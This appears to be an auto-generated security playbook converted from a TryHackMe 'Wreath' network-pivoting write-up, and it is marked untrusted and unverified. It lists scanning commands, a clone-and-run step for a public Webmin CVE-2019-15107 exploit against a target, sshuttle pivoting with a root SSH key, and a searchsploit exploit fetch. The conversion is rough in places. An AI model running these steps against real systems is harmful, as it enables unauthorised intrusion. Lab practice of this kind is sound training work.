---
id: challenge-webserver-d78bb4
name: WEBSERVER
description: This is a write-up for tryhackme room wreath, which covering Pivoting through the network. first take a not of available resources. There are three machines on the network There is at least one public facing webserver There is a self-hosted git server somewhere on the network The git server is internal, so Thomas may have pushed sensitive information into it There is a PC running on the network that has antivirus installed, meaning we can hazard a guess that this is likely to be Windows By the sounds of it this is likely to be the server variant of Windows, which might work in our favour The (
category: web
triggers: [webserver, file_upload, unknown]
tools: [nmap, curl, netcat, python, file, exiftool, tcpdump, git, evil-winrm]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: munazzir-tryhackme-writeup-9fcd7e1c03cb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# WEBSERVER

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-9fcd7e1c03cb.json` (`TECH-DD0FC4576CC9F113`)
**Source validation:** `imported`

## When to use

- WEBSERVER
- file_upload
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sC -sV -oN initial -p 1-15000 {target_ip}     OR

nmap -min-rate 300 -A -oN initial -p 1-15000 {target_ip}
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
git clone https://github.com/MuirlandOracle/CVE-2019-15107

cd CVE-2019-15107 && pip3 install -r requirements.txt

chmod +x ./CVE-2019-15107.py)

./CVE-2019-15107.py TARGET_IP
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** sshuttle -r root@{target_ip} --ssh-cmd "ssh -i id_rsa" {target_ip}/24 -x {target_ip}

### 4. Documented command 4

Run the documented command 4 and inspect its output.

```bash
sudo python3 -m http.server 80
```

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
./nmap-Munaz -sn {target_ip}-255 -oN scan-Munaz
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** searchsploit -m 43777.py

## Placeholders to review

`CVE`, `TARGET_IP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
